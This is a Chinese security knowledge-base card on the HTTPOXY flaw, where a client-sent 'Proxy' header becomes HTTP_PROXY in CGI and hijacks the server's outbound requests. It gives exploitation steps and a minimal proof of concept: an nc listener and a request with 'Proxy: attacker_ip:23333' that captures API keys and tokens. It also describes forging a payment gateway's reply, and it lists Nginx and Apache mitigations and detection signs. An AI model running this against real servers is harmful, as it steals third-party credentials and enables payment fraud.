---
id: web-generic-httproxy-cgi-env-http-proxy-header-hijack
title: HTTPOXY：请求头 Proxy 被 CGI 映射为环境变量 HTTP_PROXY，覆盖出站代理配置，劫持服务端对外请求泄露 Token 并篡改响应
type: scenario
domain: web
path: web/generic
technique: cgi-proxy-header-http-proxy-env-hijack
tags:
- web
- cgi
- environment-variable
- http-proxy
- header-injection
- credential-leak
- response-forgery
- proxy-hijack
- http
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1545
  verified_at: '2026-12-22T17:00:38+08:00'
  notes: 已对照原文核对：CGI 请求头 Proxy 映射为 HTTP_PROXY 覆盖出站代理的机制、三条利用限制、nc 监听加 Proxy 头的最小验证与两类利用场景均与原文一致；无本地图片，1 张外链截图未下载但正文已文字描述；卡内已匿名化第三方 API 与来源团队；与同类 CGI 环境变量卡机制不同，不构成重复
url: /docs/web/generic/web-generic-httproxy-cgi-env-http-proxy-header-hijack/
draft: false
kb_aliases:
- HTTPOXY
- httpoxy
- CGI 环境变量劫持
- HTTP_PROXY 环境变量劫持
- Proxy 头覆盖 HTTP_PROXY
- CGI Proxy 头劫持出站请求
- CGI 环境变量覆盖
---

## 一句话结论

CGI 运行时按规范把 HTTP 请求头 `Proxy` 映射为环境变量 `HTTP_PROXY`，恰好与 CGI 进程用于配置出站代理的环境变量 `HTTP_PROXY` 同名：攻击者在任意请求里加一个 `Proxy: <攻击者IP>:<端口>` 头，即可在当次请求内把 CGI 程序向外发起的 HTTP 请求劫持到自己的假代理，窃取请求中的 AccessToken、API Key 等敏感信息，或篡改返回包（如把支付失败改为支付成功）。

## 原理

- **CGI 的请求头→环境变量映射**：CGI 规范规定 Web 服务器把 HTTP 请求头转换为环境变量，规则是头名转大写、`-` 转 `_`、加 `HTTP_` 前缀（如 `User-Agent` → `HTTP_USER_AGENT`）。因此非标准的请求头 `Proxy` 会被映射成 `HTTP_PROXY`。
- **撞名**：`HTTP_PROXY` 本身又是事实标准的代理配置环境变量，许多 HTTP 客户端库/运行时在未显式指定代理时读取它来决定出站代理。二者同名导致攻击者用请求头即可覆盖 CGI 进程的代理配置。
- **作用域**：请求头带来的 `HTTP_PROXY` 只对该次请求的 CGI 进程环境有效，不会污染全局配置。
- **为什么成立**：请求头完全由客户端控制，CGI 映射规则是固定的；`Proxy` 并非 IANA 注册的标准 HTTP 请求头，却被无条件映射进环境；只要该次请求处理过程中 CGI 程序向外部发起 HTTP 请求且其客户端读取 `HTTP_PROXY`，请求就会带着原样 URL、头与凭据发往攻击者监听的代理。
- **危害**：① 明文 HTTP 请求中的身份信息（AccessToken、gsid、key 等）被假代理接收，造成敏感信息泄露；② 假代理可改写响应，对原站点实施欺骗（原文场景：电商网站经代理向支付网关发请求，把「支付失败」的返回改为「支付成功」）。

## 触发条件

- 目标以 CGI 方式运行（或任何把请求头按 CGI 规则映射为 `HTTP_*` 环境变量的运行时）；
- 该次请求处理中 CGI 程序会对外发起 HTTP 请求；
- CGI 程序/HTTP 客户端依赖 `HTTP_PROXY` 环境变量设置出站代理；
- 出站通信为 HTTP 明文。原文列出的不可利用情形：CGI 程序不对外发请求；CGI 程序不依赖 `HTTP_PROXY` 变量；CGI 程序与外部使用非 HTTP 协议（原文举例 HTTPS）通信。

## 利用步骤

1. 在攻击者主机上监听一个端口充当假代理（原文用 `nc` 监听 23333）。
2. 向受害站点发送任意请求，在请求头中加入 `Proxy: <攻击者IP>:<端口>`（原文示例为 `Proxy: x.x.27.216:23333`）。
3. 受害 CGI 程序处理该请求时向第三方发起的 HTTP 请求被导向攻击者端口；原文中受害站点向某第三方地图类 REST API 请求数据时被截获，请求 URL 中携带的 API KEY 一并暴露。
4. 攻击者除记录请求外，还可返回伪造响应给 CGI 程序，实现响应篡改（如支付结果由失败改为成功）。

## PoC

无完整利用脚本；原文给出最小验证方式（原文结果：截获到受害站点发往第三方 API 的请求并看到其 KEY）：

```
# 攻击者主机：监听假代理
nc -lvp 23333

# 向目标 CGI 站点发送带 Proxy 头的请求（任意路径均可）
GET / HTTP/1.1
Host: victim
Proxy: attacker_ip:23333
```

## 变体与关联

- 两个利用场景（原文）：① 窃取 CGI 出站请求中的 AccessToken/gsid/key 等身份信息；② 篡改支付网关等返回包实施欺骗。
- 同源家族：与 Shellshock（CGI 环境变量被 bash 当作函数定义解析执行命令）、GoAhead LD_PRELOAD 环境变量注入同属 CGI 环境变量攻击面，但本漏洞是覆盖代理配置而非注入代码。
- 覆盖仅对当次请求生效，批量/重放探测需逐请求携带 `Proxy` 头。

## 检测与防御

- Nginx：在调用 FastCGI 处将 `HTTP_PROXY` 置空：`fastcgi_param HTTP_PROXY "";`
- Apache：借助 mod_headers 让 `Proxy` 头失效：`RequestHeader unset Proxy early`
- 通用：在入口/WAF 丢弃 `Proxy` 请求头；应用或运行时显式设置出站代理而不依赖环境变量；在 CGI 运行时清空 `HTTP_PROXY`。
- 检测：访问日志中出现 `Proxy:` 请求头；CGI 进程向未知代理地址发起出站连接；第三方 API 凭据在异常来源被使用。
